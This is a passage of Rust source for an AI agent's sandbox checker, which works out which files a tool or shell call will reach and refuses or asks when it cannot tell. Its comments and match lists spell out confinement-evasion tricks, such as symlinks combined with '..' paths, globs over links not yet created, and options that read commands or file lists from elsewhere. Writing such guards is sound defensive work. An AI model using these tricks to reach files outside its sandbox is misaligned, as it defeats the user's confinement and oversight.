//! Which files a tool call will touch, for the `/sandbox` confinement.
//!
//! File tools are read the way the tool itself reads its arguments; shell
//! tools go through [`super::shell_words`]. What cannot be worked out from
//! the text of the call is reported in [`Reach::unclear`], and the sandbox
//! then refuses (strict) or asks (ask).
//!
//! This looks at the call, not at what a program does once it runs: a build
//! or a script file can still open any file the user can, and a link that an
//! earlier part of the same command unpacks is not there to be seen yet.
//! Only the operating system can confine that.

use std::collections::{HashMap, HashSet};
use std::path::{Component, Path, PathBuf};

use super::sandbox::{canonicalize_lenient, collect_paths_from_unknown_args};
use super::shell_words::{NUMBER, Token, Vars, Word, tokenize};

/// Directory entries looked at for one call before giving up.
const MAX_ENTRIES: usize = 100_000;
const MAX_NESTING: usize = 8;

#[derive(Default)]
pub(super) struct Reach {
    /// As written, and the real location (symlinks and `..` resolved).
    pub paths: Vec<(String, PathBuf)>,
    /// Why the list above may be incomplete.
    pub unclear: Vec<String>,
    seen: HashSet<PathBuf>,
    entries: usize,
}

impl Reach {
    fn touch(&mut self, cwd: &Path, path: &str) {
        let expanded = PathBuf::from(shellexpand::tilde(path).as_ref());
        self.touch_path(path, &cwd.join(expanded));
    }

    fn touch_path(&mut self, shown: &str, path: &Path) {
        if is_harmless_device(path) {
            return;
        }
        let real = canonicalize_lenient(path);
        if self.seen.insert(real.clone()) {
            self.paths.push((shown.to_string(), real));
        }
    }

    fn unclear(&mut self, why: impl Into<String>) {
        let why = why.into();
        if !self.unclear.contains(&why) {
            self.unclear.push(why);
        }
    }

    /// Count one directory entry; false when there are too many to go on.
    fn budget(&mut self) -> bool {
        self.entries += 1;
        if self.entries > MAX_ENTRIES {
            self.unclear("it covers too many files to check");
        }
        self.entries <= MAX_ENTRIES
    }
}

/// Devices that hold no file data. `/dev/fd/N` was opened by something that
/// has been looked at already.
fn is_harmless_device(path: &Path) -> bool {
    let Some(name) = path.to_str().and_then(|p| p.strip_prefix("/dev/")) else {
        return false;
    };
    matches!(
        name,
        "null" | "zero" | "full" | "random" | "urandom" | "tty" | "stdin" | "stdout" | "stderr"
    ) || name
        .strip_prefix("fd/")
        .is_some_and(|n| !n.is_empty() && n.chars().all(|c| c.is_ascii_digit()))
}

/// The files `tool` touches when called with `args` in `cwd`. Tools that are
/// neither file nor shell tools touch none.
pub(super) fn reach(tool: &str, args: &str, cwd: &Path) -> Reach {
    let mut out = Reach::default();
    // The engine turns JSON into the tool's text form, and `execute_tool`
    // does so again: look at each form a tool may be handed.
    let mut form = args.to_string();
    for round in 0..4 {
        let next = crate::tools::normalize_tool_args(tool, &form);
        if next == form {
            if round == 0 {
                tool_reach(&mut out, tool, &form, cwd);
            }
            break;
        }
        form = next;
        tool_reach(&mut out, tool, &form, cwd);
    }
    out
}

fn tool_reach(out: &mut Reach, tool: &str, args: &str, cwd: &Path) {
    let word = |n: usize| args.split_whitespace().nth(n);
    match tool {
        "terminal" => shell_reach(out, args, cwd),
        "fs" => {
            if args.trim_start().starts_with('{') {
                json_reach(out, args, cwd);
            } else {
                let (command, rest) = args.split_once(' ').unwrap_or((args, ""));
                let first = rest.split(' ').next().unwrap_or("");
                match command {
                    "read" | "list" | "stat" => out.touch(cwd, rest),
                    "write" | "find" => out.touch(cwd, first),
                    "cat" => out.touch(cwd, word(1).unwrap_or("")),
                    "tree" => out.touch(cwd, word(1).unwrap_or(".")),
                    "glob" => out.touch(cwd, &crate::tools::fs::split_glob(rest).0),
                    _ => {}
                }
            }
        }
        "edit" => {
            if args.trim_start().starts_with('{') {
                json_reach(out, args, cwd);
            } else {
                let (command, rest) = args.split_once(' ').unwrap_or((args, ""));
                match command {
                    "read" => out.touch(cwd, word(1).unwrap_or("")),
                    "write" | "replace" | "patch" => {
                        out.touch(cwd, rest.split(' ').next().unwrap_or(""))
                    }
                    "diff" | "rewrite" => out.touch(cwd, rest.lines().next().unwrap_or("").trim()),
                    "lines" => {
                        let target = rest.split(" ||| ").next().unwrap_or("").trim();
                        let path = target.rsplit_once(' ').map_or("", |(path, _)| path);
                        out.touch(cwd, path.trim());
                    }
                    _ => {}
                }
            }
        }
        "search" => {
            if let Ok(search) = crate::tools::search::parse_search_args(args) {
                out.touch(cwd, search.path);
            }
        }
        "grep" => {
            if let Some((_, path)) = args.rsplit_once(' ') {
                out.touch(cwd, path.trim());
            }
        }
        "git" => git_reach(out, args, cwd),
        "test" => out.touch(cwd, word(1).unwrap_or(".")),
        "refactor" => {
            if let Some(path) = word(1) {
                out.touch(cwd, path);
            }
        }
        "lsp" => match args.split(' ').nth(1) {
            // Not a path: every diagnostic already collected.
            Some("/all") if args.starts_with("diagnostics ") => {}
            Some(path) => out.touch(cwd, path),
            None => {}
        },
        "vision" => out.touch(cwd, args.split("--question").next().unwrap_or("").trim()),
        "repo_map" => out.touch(cwd, args),
        "code_execution" => out.unclear("it runs Python code"),
        "android" => {
            let mut parts = args.splitn(3, ' ').map(str::trim);
            if parts.next() == Some("files") {
                let operation = parts.next().unwrap_or("");
                let path = match (operation, parts.next().unwrap_or("")) {
                    ("list" | "ls", "") => "/sdcard",
                    ("write", rest) => rest.split(' ').next().unwrap_or(""),
                    (_, rest) => rest,
                };
                out.touch(cwd, path);
            }
        }
        name => {
            // The user's own command line, with these arguments put into it
            // (unquoted) somewhere.
            if crate::tools::custom::get_custom_tools()
                .iter()
                .any(|t| t.name() == name)
            {
                if args.contains([
                    ';', '|', '&', '$', '`', '<', '>', '(', '\'', '"', '\\', '\n',
                ]) {
                    out.unclear("shell syntax in the arguments of a custom command");
                }
                for word in args.split_whitespace() {
                    for path in path_candidates(word, "") {
                        out.touch(cwd, &path);
                    }
                }
            }
        }
    }
}

/// A call that stayed JSON, because the text form could not hold its path.
fn json_reach(out: &mut Reach, args: &str, cwd: &Path) {
    let value: serde_json::Value = serde_json::from_str(args.trim()).unwrap_or_default();
    // Which of the two wins depends on the tool.
    let named: Vec<&str> = ["file", "path"]
        .iter()
        .filter_map(|key| value.get(key)?.as_str())
        .collect();
    for path in &named {
        out.touch(cwd, path);
    }
    if named.is_empty() {
        // No shape the tool knows. It will most likely refuse the call;
        // anything in it that looks like a path counts.
        for path in collect_paths_from_unknown_args(args) {
            out.touch(cwd, &path);
        }
    }
}

fn git_reach(out: &mut Reach, args: &str, cwd: &Path) {
    let (dir, args) = match args.strip_prefix("--repo ") {
        Some(rest) => rest.split_once(' ').unwrap_or((rest, "")),
        None => (".", args),
    };
    let dir = cwd.join(dir);
    out.touch_path(&dir.to_string_lossy(), &dir);
    touch_repository(out, &dir);
    let (command, rest) = args.split_once(' ').unwrap_or((args, ""));
    if !matches!(
        command,
        "diff" | "log" | "show" | "checkout" | "add" | "push"
    ) {
        return;
    }
    // Arguments it cannot split are refused by the tool.
    for word in crate::tools::git::split_git_args(rest).unwrap_or_default() {
        for path in path_candidates(&word, "git") {
            out.touch(&dir, &path);
        }
    }
}

/// Git works on the whole repository, also when started below its root.
fn touch_repository(out: &mut Reach, dir: &Path) {
    let real = canonicalize_lenient(dir);
    if let Some(root) = real.ancestors().find(|d| d.join(".git").exists()) {
        out.touch_path(&root.to_string_lossy(), root);
    }
}

/// Every part of an argument that a program could take for a path: the word
/// itself, the value of `--file=x` and `-fx`, what follows `@` or `:`, and
/// path-like pieces of longer text.
fn path_candidates(word: &str, command: &str) -> Vec<String> {
    let mut out = Vec::new();
    if word.is_empty() || word == "-" || word == "--" {
        return out;
    }
    if !word.starts_with('-') {
        out.push(word.to_string());
    } else if !word.starts_with("--") {
        // `-f/etc/x`, and `-rf/etc/x` where `r` is an option of its own. The
        // value can start at any letter. Compilers do not combine options.
        let single = matches!(
            command,
            "cc" | "gcc" | "g++" | "c++" | "clang" | "clang++" | "rustc" | "ld"
        );
        let delimiter = matches!(command, "cut" | "sort" | "awk" | "gawk" | "mawk")
            && word.len() == 3
            && !word.ends_with('~');
        let starts = word.char_indices().skip(2).map(|(i, _)| i);
        if !delimiter {
            out.extend(
                starts
                    .take(if single { 1 } else { 16 })
                    .map(|i| word[i..].to_string()),
            );
        }
    }
    for (i, c) in word.char_indices() {
        if !matches!(c, '=' | '@' | ':' | ',') {
            continue;
        }
        let rest = &word[i + 1..];
        if c == ':' && rest.starts_with("//") && !names_a_file(&word[..i]) {
            // A URL: nothing in it is a local path.
            break;
        }
        if matches!(c, '=' | '@') || looks_like_path(rest) {
            out.push(rest.to_string());
        }
        // `curl -F 'x=<file'` and `x=@"file"`.
        let bare = rest.trim_start_matches(['<', '"']);
        if bare.len() < rest.len() && matches!(c, '=' | '@') {
            out.push(bare.to_string());
        }
        // `PYTHONPATH=..:src`: each part of a list.
        let part = word[..i].rsplit(['=', '@', ':', ',']).next().unwrap_or("");
        if looks_like_path(part) {
            out.push(part.to_string());
        }
    }
    // Without a space in it only `..` counts: `'(/a|/b)'` is a pattern.
    let spaced = word.contains(char::is_whitespace);
    if spaced || word.contains("..") {
        out.extend(
            word.split(|c: char| c.is_whitespace() || "'\"`;|&()<>[]{}=,".contains(c))
                // `$HOME` in text that some program hands to a shell.
                .map(|piece| match piece.strip_prefix("$HOME") {
                    Some(rest) if rest.is_empty() || rest.starts_with('/') => format!("~{rest}"),
                    _ => piece.to_string(),
                })
                .filter(|piece| {
                    looks_like_path(piece)
                        && piece.chars().any(|c| c != '/')
                        && (spaced || piece.split('/').any(|part| part == ".."))
                }),
        );
    }
    out.retain(|path| !path.is_empty());
    out
}

fn names_a_file(scheme: &str) -> bool {
    scheme.to_ascii_lowercase().ends_with("file")
}

fn looks_like_path(text: &str) -> bool {
    text.starts_with('/')
        || text.starts_with('~')
        || Path::new(text)
            .components()
            .any(|c| matches!(c, Component::ParentDir))
}

fn shell_reach(out: &mut Reach, script: &str, cwd: &Path) {
    let mut shell = Shell {
        out,
        cwds: vec![cwd.to_path_buf()],
        earlier: Vec::new(),
        changed: HashSet::new(),
        repeats: false,
        looped: false,
        followable: true,
        depth: 0,
    };
    shell.script(script);
}

/// The name a program goes by, however it was reached: `/usr/bin/Sed`,
/// `python.exe`, and Homebrew's `gsed` and `gtimeout`.
fn program_name(text: &str) -> String {
    let name = text.rsplit(['/', '\\']).next().unwrap_or("");
    let name = name.to_ascii_lowercase();
    let name = name.strip_suffix(".exe").unwrap_or(&name);
    match name.strip_prefix('g') {
        Some(
            gnu @ ("sed" | "tar" | "find" | "xargs" | "timeout" | "env" | "nice" | "nohup"
            | "stdbuf" | "ln" | "cp" | "ls" | "du"),
        ) => gnu.to_string(),
        _ => name.to_string(),
    }
}

/// Commands that open none of their arguments.
fn opens_nothing(name: &str) -> bool {
    matches!(
        name,
        "echo"
            | "printf"
            | ":"
            | "true"
            | "false"
            | "exit"
            | "return"
            | "break"
            | "continue"
            | "tr"
            | "seq"
            | "sleep"
            | "expr"
            | "basename"
            | "dirname"
            | "kill"
            | "for"
            | "select"
            | "case"
            | "esac"
            | "fi"
            | "done"
            | "}"
    )
}

/// Commands that take their work, or a list of files, from somewhere other
/// than their arguments.
fn works_unseen(name: &str) -> bool {
    matches!(
        name,
        "xargs"
            | "parallel"
            | "cpio"
            | "pax"
            | "source"
            | "."
            // These change shell behavior or use grammar this reader cannot
            // follow safely. Refuse rather than guess what runs or matches.
            | "alias"
            | "shopt"
            | "coproc"
            | "popd"
            | "at"
            | "batch"
            | "crontab"
            | "ed"
            | "ex"
            | "vi"
            | "vim"
            | "nvim"
            | "emacs"
            | "gdb"
            | "expect"
            | "tclsh"
            | "pwsh"
            | "powershell"
    )
}

fn is_shell(name: &str) -> bool {
    matches!(
        name,
        "sh" | "bash"
            | "rbash"
            | "dash"
            | "zsh"
            | "ksh"
            | "mksh"
            | "yash"
            | "ash"
            | "fish"
            | "csh"
            | "tcsh"
    )
}

/// Values of a shell's `-o` that change neither what a word means nor which
/// files a pattern matches.
fn is_plain_shell_option(name: &str) -> bool {
    matches!(
        name,
        "errexit"
            | "noclobber"
            | "noexec"
            | "noglob"
            | "nounset"
            | "pipefail"
            | "posix"
            | "verbose"
            | "xtrace"
    )
}

/// Letters of the options that take program text, for language runtimes.
fn inline_code_options(name: &str) -> Option<&'static str> {
    Some(
        match name.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.') {
            "python" | "pypy" | "py" | "pythonw" | "ipython" => "c",
            "perl" => "eE",
            "ruby" | "lua" | "luajit" | "rscript" | "osascript" => "e",
            "node" | "nodejs" | "bun" | "deno" | "tsx" | "ts-node" => "ep",
            "php" => "rBRE",
            "julia" => "eE",
            _ => return None,
        },
    )
}

/// Programs that run the command in their arguments, besides the wrappers
/// the risk check knows.
fn is_wrapper(name: &str) -> bool {
    super::is_command_wrapper(name)
        || matches!(
            name,
            "sudo"
                | "doas"
                | "su"
                | "runuser"
                | "pkexec"
                | "script"
                | "flock"
                | "strace"
                | "ltrace"
                | "busybox"
                | "toybox"
                | "unshare"
                | "chroot"
                | "tmux"
                | "screen"
                | "setpriv"
                | "prlimit"
                | "systemd-run"
                | "caffeinate"
                | "winpty"
        )
        || is_project_runner(name)
}

/// Tools that start a program in a project's environment: `uv run python -c …`.
fn is_project_runner(name: &str) -> bool {
    matches!(
        name,
        "uv" | "uvx"
            | "poetry"
            | "pipenv"
            | "pdm"
            | "hatch"
            | "rye"
            | "pixi"
            | "conda"
            | "mamba"
            | "npx"
            | "pnpx"
            | "bunx"
            | "bundle"
            | "direnv"
            | "mise"
            | "nix"
            | "nix-shell"
    )
}

/// Long options that name a program to run, or a file that lists more files.
/// GNU programs accept any unambiguous beginning of an option.
fn takes_unseen_work(option: &str) -> bool {
    let name = option.split('=').next().unwrap_or(option);
    [
        "--files-from",
        "--files0-from",
        "--input-file",
        "--checkpoint-action",
        "--to-command",
        "--use-compress-program",
        "--split-string",
        "--pre",
        "--eval",
    ]
    .iter()
    .any(|full| {
        full == &name
            || (name.len() >= 5
                && full.starts_with(name)
                && !matches!(
                    name,
                    "--file" | "--files" | "--input" | "--check" | "--checkpoint" | "--split"
                ))
    })
}

fn has_letter(args: &[Word], letters: &str) -> bool {
    args.iter().any(|a| {
        a.text.starts_with('-')
            && !a.text.starts_with("--")
            && a.text.contains(|c| letters.contains(c))
    })
}

/// Commands that go through symlinks they find below their arguments.
fn follows_links(name: &str, args: &[Word]) -> bool {
    let long = |start: &str| args.iter().any(|a| a.text.starts_with(start));
    let any = |names: &[&str]| args.iter().any(|a| names.contains(&a.text.as_str()));
    match name {
        "grep" | "egrep" | "fgrep" => has_letter(args, "R") || long("--deref"),
        "rg" | "fd" | "cp" | "ls" | "du" | "rsync" => {
            has_letter(args, "L") || long("--follow") || long("--deref") || long("--copy-l")
        }
        "find" => any(&["-L", "-follow", "-exec", "-ok"]),
        "tree" => has_letter(args, "l"),
        "tar" | "bsdtar" => {
            has_letter(args, "h")
                || long("--deref")
                || args
                    .first()
                    .is_some_and(|a| !a.text.starts_with('-') && a.text.contains('h'))
        }
        "zip" | "scp" => true,
        _ => false,
    }
}

struct Shell<'a> {
    out: &'a mut Reach,
    /// The directories the next command may run in.
    cwds: Vec<PathBuf>,
    /// Directories a failing `cd x && …` would have stayed in.
    earlier: Vec<PathBuf>,
    /// Known variables the script may set itself.
    changed: HashSet<&'static str>,
    /// Has a loop or a function, so a `cd` may run more than once.
    repeats: bool,
    /// A loop, function or trap came before this point: what follows may run
    /// more than once, or in another order.
    looped: bool,
    /// False once a script around this one has something that can change a
    /// loop variable unseen: `eval` runs in the same shell.
    followable: bool,
    depth: usize,
}

impl Shell<'_> {
    fn script(&mut self, script: &str) {
        self.depth += 1;
        if self.depth > MAX_NESTING {
            self.out.unclear("commands nested too deeply");
        } else {
            self.read(script);
        }
        self.depth -= 1;
    }

    fn read(&mut self, script: &str) {
        for name in ["HOME", "PWD", "CDPATH"] {
            if mentions(script, name) {
                self.changed.insert(name);
            }
        }
        if defines_function(script, "pwd") {
            self.changed.insert("PWD");
        }
        // Setting these does what `alias`, `hash` and `shopt` do.
        for name in ["BASH_ALIASES", "BASH_CMDS", "BASHOPTS"] {
            if mentions(script, name) {
                self.out.unclear(format!("it uses {name}"));
            }
        }
        let vars = Vars {
            home: dirs::home_dir()
                .filter(|_| !self.changed.contains("HOME"))
                .map(|home| home.to_string_lossy().into_owned()),
            pwd: !self.changed.contains("PWD"),
        };
        let tokens = match tokenize(script, &vars) {
            Ok(tokens) => tokens,
            Err(what) => return self.out.unclear(format!("it has {what}")),
        };
        self.repeats |= tokens.windows(2).any(|pair| {
            matches!(pair, [Token::Op("("), Token::Op(")")])
                || matches!(&pair[0], Token::Word(w)
                    if matches!(w.raw.as_str(), "for" | "while" | "until" | "select" | "function"))
        });

        // `for name in words; do … done`: inside the body, `$name` is one
        // of the words.
        let follows_loops = self.followable && loops_can_be_followed(script, &tokens);
        self.followable = follows_loops;
        // `ln -s "$PWD" sub/l; cat sub/l/../x`: `..` then leaves the link's
        // target, and the link is not there to be seen yet.
        let texts = || {
            tokens.iter().filter_map(|token| match token {
                Token::Word(word) | Token::Redirect(word) => Some(word.text.as_str()),
                Token::Op(_) => None,
            })
        };
        if texts().any(|t| t.split(|c| !is_name_char(c)).any(|part| part == "ln"))
            && texts().any(|t| t.contains(".."))
        {
            self.out.unclear("`ln` together with a `..` path");
        }
        let exports = exported_names(&tokens);
        let mut pending: Option<Loop> = None;
        let mut loops: Vec<Loop> = Vec::new();
        let mut depth = 0usize;

        let mut words: Vec<Word> = Vec::new();
        let mut before = "";
        for token in tokens.into_iter().chain([Token::Op("\n")]) {
            match token {
                Token::Word(word) => {
                    self.looped |= matches!(
                        word.raw.as_str(),
                        "for" | "while" | "until" | "select" | "function"
                    );
                    if words.is_empty() {
                        // Only `do` right after the loop's head opens it.
                        let head = pending.take();
                        if word.raw == "do" {
                            depth += 1;
                            loops.extend(head.map(|head| Loop { depth, ..head }));
                        }
                    }
                    // Any `done` closes a body: too early is safe, too late
                    // is not.
                    if word.text == "done" {
                        depth = depth.saturating_sub(1);
                        loops.retain(|open| open.depth <= depth);
                    }
                    words.push(word);
                }
                Token::Redirect(word) => {
                    self.run_inner(&word);
                    match each_value(std::slice::from_ref(&word), &loops, false) {
                        Some(variants) => {
                            for variant in &variants {
                                self.argument(&variant[0], |text| vec![text.to_string()]);
                            }
                        }
                        None => self.argument(&word, |text| vec![text.to_string()]),
                    }
                }
                Token::Op(op) => {
                    let words = std::mem::take(&mut words);
                    self.looped |= before == "(" && op == ")" && words.is_empty();
                    match each_value(&words, &loops, true) {
                        Some(variants) => {
                            for variant in &variants {
                                self.command(variant, before, op);
                            }
                        }
                        None => self.command(&words, before, op),
                    }
                    if !words.is_empty() {
                        pending = self
                            .loop_head(script, &words, &exports)
                            .filter(|_| follows_loops);
                    }
                    if !matches!(op, "&&" | "|" | "(") {
                        // From here on the list may have stopped early.
                        let earlier = std::mem::take(&mut self.earlier);
                        self.add_cwds(earlier);
                    }
                    before = op;
                }
            }
        }
    }

    /// `for name in a b c`, when `$name` in the body can only be one of the
    /// words. An exported variable reaches the programs the body runs, so
    /// its values count as paths here.
    fn loop_head(&mut self, script: &str, words: &[Word], exports: &[String]) -> Option<Loop> {
        let at = words.iter().position(|w| {
            !matches!(
                w.raw.as_str(),
                "do" | "then" | "else" | "{" | "!" | "time" | "if" | "elif" | "while" | "until"
            )
        })?;
        let [head, name, word_in, values @ ..] = &words[at..] else {
            return None;
        };
        if head.raw != "for" || word_in.raw != "in" {
            return None;
        }
        if std::env::var_os(&name.raw).is_some()
            || exports.iter().any(|set| set == "*" || *set == name.text)
        {
            for value in values {
                self.argument(value, |text| path_candidates(text, ""));
            }
            return None;
        }
        let known = values
            .iter()
            .all(|v| v.unclear.is_none() && v.commands.is_empty());
        (known && is_loop_variable(script, &name.raw)).then(|| Loop {
            name: name.raw.clone(),
            values: values.to_vec(),
            depth: 0,
        })
    }

    /// A subshell: its `cd` does not reach the commands after it.
    fn inner(&mut self, run: impl FnOnce(&mut Shell<'_>)) {
        let mut inner = Shell {
            out: self.out,
            cwds: self.cwds.clone(),
            earlier: Vec::new(),
            changed: self.changed.clone(),
            repeats: self.repeats,
            looped: self.looped,
            followable: self.followable,
            depth: self.depth,
        };
        run(&mut inner);
    }

    fn run_inner(&mut self, word: &Word) {
        for command in &word.commands {
            self.inner(|shell| shell.script(command));
        }
    }

    fn add_cwds(&mut self, more: Vec<PathBuf>) {
        for cwd in more {
            if !self.cwds.contains(&cwd) {
                self.cwds.push(cwd);
            }
        }
        if self.cwds.len() > 32 {
            self.cwds.truncate(32);
            self.out.unclear("it changes directory too often to follow");
        }
    }

    fn touch(&mut self, path: &str) {
        for cwd in &self.cwds {
            self.out.touch(cwd, path);
        }
    }

    fn unclear_word(&mut self, word: &Word) -> bool {
        if let Some(what) = &word.unclear {
            self.out.unclear(format!("it uses {what}"));
        }
        word.unclear.is_some()
    }

    fn argument(&mut self, word: &Word, candidates: impl Fn(&str) -> Vec<String>) {
        if self.unclear_word(word) {
            return;
        }
        if word.text.to_ascii_lowercase().contains("file:") && word.text.contains(['%', '{', '[']) {
            self.out.unclear("a file: URL with an encoded path");
        }
        for path in candidates(&word.text) {
            if word.glob && path.contains(['*', '?', '[']) {
                self.wildcard(&path);
            } else if path != "/dev/null" {
                // The shell's null device, on Windows too, where joining it
                // to a directory would make it a file on that drive. Only
                // this exact spelling: the file tools have no such device.
                self.touch(&path);
            }
        }
    }

    /// Everything a pattern matches now: a match can be a symlink.
    fn wildcard(&mut self, pattern: &str) {
        let expanded = shellexpand::tilde(pattern).into_owned();
        // `mkdir new; cat new*/../../x`: what it matches may not exist yet.
        if looks_like_path(&expanded) {
            self.touch(pattern);
        }
        let base = crate::tools::fs::split_glob(&expanded).0;
        self.touch(&base);
        for cwd in self.cwds.clone() {
            let mut found = vec![PathBuf::new()];
            for part in cwd.join(&expanded).components() {
                let name = part.as_os_str().to_string_lossy();
                if !matches!(part, Component::Normal(_)) || !name.contains(['*', '?', '[']) {
                    found.iter_mut().for_each(|dir| dir.push(part));
                    continue;
                }
                let mut next = Vec::new();
                for dir in &found {
                    // Some shells let `.*` match `..`.
                    if name.starts_with('.') && matches_pattern(&name, "..") {
                        next.push(dir.join(".."));
                    }
                    for entry in std::fs::read_dir(dir).into_iter().flatten().flatten() {
                        if !self.out.budget() {
                            return;
                        }
                        if matches_pattern(&name, &entry.file_name().to_string_lossy()) {
                            next.push(entry.path());
                        }
                    }
                }
                found = next;
            }
            for path in found {
                self.out.touch_path(pattern, &path);
            }
        }
    }

    /// Where symlinks below `dir` lead, followed until nothing new turns up.
    fn links_below(&mut self, dir: PathBuf) {
        let mut todo = vec![canonicalize_lenient(&dir)];
        let mut walked = HashSet::new();
        while let Some(dir) = todo.pop() {
            if !walked.insert(dir.clone()) {
                continue;
            }
            for entry in walkdir::WalkDir::new(&dir).into_iter().flatten() {
                if !self.out.budget() {
                    return;
                }
                if entry.path_is_symlink() && entry.depth() > 0 {
                    let real = canonicalize_lenient(entry.path());
                    self.out.touch_path(&entry.path().to_string_lossy(), &real);
                    if real.is_dir() {
                        todo.push(real);
                    }
                }
            }
        }
    }

    /// One simple command, between the operators `before` and `after`.
    fn command(&mut self, words: &[Word], before: &str, after: &str) {
        for word in words {
            self.run_inner(word);
        }
        let mut words = words;
        let mut negated = false;
        while let Some(first) = words.first() {
            match first.raw.as_str() {
                "!" => negated = true,
                "if" | "then" | "else" | "elif" | "while" | "until" | "do" | "{" => {}
                "function" => match words.get(2) {
                    // `function name { command`
                    Some(body) if body.raw == "{" => words = &words[2..],
                    Some(_) => return self.out.unclear("a function it cannot follow"),
                    None => return,
                },
                // `for name do command`: no `;` is needed before the `do`.
                "for" | "select" if words.get(2).is_some_and(|w| w.raw == "do") => {
                    words = &words[2..];
                }
                _ => {
                    let Some(value) = assigned_value(first) else {
                        break;
                    };
                    // `X=$Y` alone opens nothing; before a command it can
                    // point the command anywhere.
                    if first.unclear.is_none() || words.len() > 1 {
                        let value = Word {
                            text: value.to_string(),
                            ..first.clone()
                        };
                        self.argument(&value, |text| path_candidates(text, ""));
                    }
                }
            }
            words = &words[1..];
        }
        let Some((program, args)) = words.split_first() else {
            return;
        };
        if self.unclear_word(program) {
            return;
        }
        if program.text.contains('/') {
            self.touch(&program.text);
        }
        let name = &program_name(&program.text);
        // `a || cd x && b` and `a | cd x && b` can reach b without the cd.
        let certain = after == "&&" && !negated && !matches!(before, "||" | "|");
        self.program(name, args, certain);
    }

    fn program(&mut self, name: &str, args: &[Word], certain: bool) {
        if matches!(name, "cd" | "chdir" | "pushd") {
            return self.change_dir(args, certain);
        }
        if works_unseen(name) {
            return self.out.unclear(format!("`{name}` works on what it reads"));
        }
        // `printf -v "$name"` sets a variable, `PWD` for one.
        if name == "printf"
            && args.iter().take(2).any(|w| w.unclear.is_some())
            && args.first().is_some_and(|w| {
                w.text.starts_with("-v")
                    || (w.unclear.is_some() && args.len() > 1 && args[1].unclear.is_some())
            })
        {
            return self.out.unclear("`printf -v` with a name it cannot tell");
        }
        if opens_nothing(name) {
            for word in args.iter().filter(|w| w.glob) {
                self.argument(word, |text| vec![text.to_string()]);
            }
            return;
        }
        // `[ $? -eq 0 ]`: a number is no file here.
        let numbers = matches!(name, "test" | "[" | "[[");
        // Outside the area nearly any command reads or writes its directory.
        self.touch(".");
        if name == "eval" || name == "trap" {
            // `trap -- 'command' EXIT`
            let start = usize::from(args.first().is_some_and(|w| w.text == "--"));
            let mut args = &args[start..];
            if name == "trap" {
                args = &args[..args.len().min(1)];
                // It runs later, wherever the script is by then.
                self.repeats = true;
                self.looped = true;
            }
            if !args.iter().any(|word| self.unclear_word(word)) {
                let text: Vec<&str> = args.iter().map(|w| w.text.as_str()).collect();
                self.script(&text.join(" "));
            }
            return;
        }
        let mut skip = HashSet::new();
        if is_shell(name) {
            self.shell_program(args, &mut skip);
        } else if let Some(letters) = inline_code_options(name) {
            self.runtime(name, args, letters);
        } else if name == "sed" || matches!(name, "awk" | "gawk" | "mawk" | "nawk") {
            self.filter_program(name, args, &mut skip);
        } else if is_wrapper(name) {
            if is_project_runner(name) && args.iter().any(|w| w.text == "-") {
                self.out
                    .unclear(format!("`{name} -` works on what it reads"));
            }
            self.wrapper(args);
        }
        match name {
            "find" => self.find_program(args),
            "git" => {
                self.git_program(args);
            }
            "make" | "gmake" if args.iter().any(|a| matches!(a.text.as_str(), "-" | "-f-")) => {
                self.out.unclear("`make -f -` works on what it reads")
            }
            // Such a link means something else once it is moved.
            "ln" if args.iter().any(|a| a.text.split('/').any(|p| p == "..")) => {
                self.out.unclear("`ln` with a `..` path")
            }
            // Runs a command, or reads its list, by a one-letter option.
            "fd" if has_letter(args, "xX") => self.out.unclear("`fd -x` runs a command"),
            "tar" | "bsdtar"
                if has_letter(args, "TI")
                    || args
                        .first()
                        .is_some_and(|a| !a.text.starts_with('-') && a.text.contains('T')) =>
            {
                self.out.unclear("`tar -T` reads its list from a file")
            }
            // Members with absolute names are then written where they say.
            "tar" | "bsdtar"
                if has_letter(args, "P")
                    || args.iter().any(|a| a.text.starts_with("--absolute"))
                    || args
                        .first()
                        .is_some_and(|a| !a.text.starts_with('-') && a.text.contains('P')) =>
            {
                self.out.unclear("`tar -P` keeps absolute paths")
            }
            "zip"
                if args
                    .iter()
                    .any(|a| a.text.starts_with('-') && a.text.ends_with('@')) =>
            {
                self.out.unclear("`zip -@` reads its list from its input")
            }
            "wget" if has_letter(args, "i") => {
                self.out.unclear("`wget -i` reads its list from a file")
            }
            "curl"
                if has_letter(args, "K") || args.iter().any(|a| a.text.starts_with("--config")) =>
            {
                self.out.unclear("`curl -K` reads its options from a file")
            }
            _ => {}
        }
        if let Some(option) = args.iter().find(|a| takes_unseen_work(&a.text)) {
            self.out.unclear(format!("it uses {}", option.raw));
        }

        // `-C dir`: the other arguments may count from there.
        let own = self.cwds.clone();
        for (i, word) in args.iter().enumerate() {
            let dir = match word.text.as_str() {
                "-C" | "--directory" | "--chdir" => args.get(i + 1).map(|w| w.text.as_str()),
                text => text
                    .strip_prefix("--directory=")
                    .or_else(|| text.strip_prefix("--chdir="))
                    .or_else(|| text.strip_prefix("-C")),
            };
            if let Some(dir) = dir {
                let more = own.iter().map(|cwd| cwd.join(dir)).collect();
                self.add_cwds(more);
            }
        }
        for (i, word) in args.iter().enumerate() {
            let number = numbers && word.unclear.as_deref() == Some(NUMBER);
            if !number && !skip.contains(&i) {
                self.argument(word, |text| path_candidates(text, name));
            }
        }
        if follows_links(name, args) {
            let mut roots: Vec<PathBuf> = args
                .iter()
                .filter(|w| w.unclear.is_none() && !w.text.starts_with('-'))
                .flat_map(|w| self.cwds.iter().map(|cwd| cwd.join(&w.text)))
                .filter(|path| path.is_dir())
                .collect();
            if roots.is_empty() {
                roots = self.cwds.clone();
            }
            for root in roots {
                self.links_below(root);
            }
        }
        self.cwds = own;
    }

    fn change_dir(&mut self, args: &[Word], certain: bool) {
        let mut targets = args
            .iter()
            .filter(|w| w.text == "-" || !w.text.starts_with('-'));
        let target = match (targets.next(), targets.next()) {
            (None, _) if self.changed.contains("HOME") => {
                return self.out.unclear("it uses $HOME");
            }
            (None, _) => "~",
            (Some(word), None) => {
                if self.unclear_word(word) {
                    return;
                }
                if word.glob || word.text == "-" || word.text.starts_with('+') {
                    return self.out.unclear(format!("it uses `cd {}`", word.raw));
                }
                word.text.as_str()
            }
            _ => return self.out.unclear("a cd with two directories"),
        };
        let target = PathBuf::from(shellexpand::tilde(target).as_ref());
        if target.is_relative() {
            let dotted = target.starts_with(".") || target.starts_with("..");
            let searched = self.changed.contains("CDPATH") || std::env::var_os("CDPATH").is_some();
            if self.repeats || (searched && !dotted) {
                return self
                    .out
                    .unclear(format!("it uses `cd {}`", target.display()));
            }
        }
        // `until cat ../x; do cd /project; done`: the commands before this one
        // run again, or a function defined before it runs, in the new place.
        if self.looped {
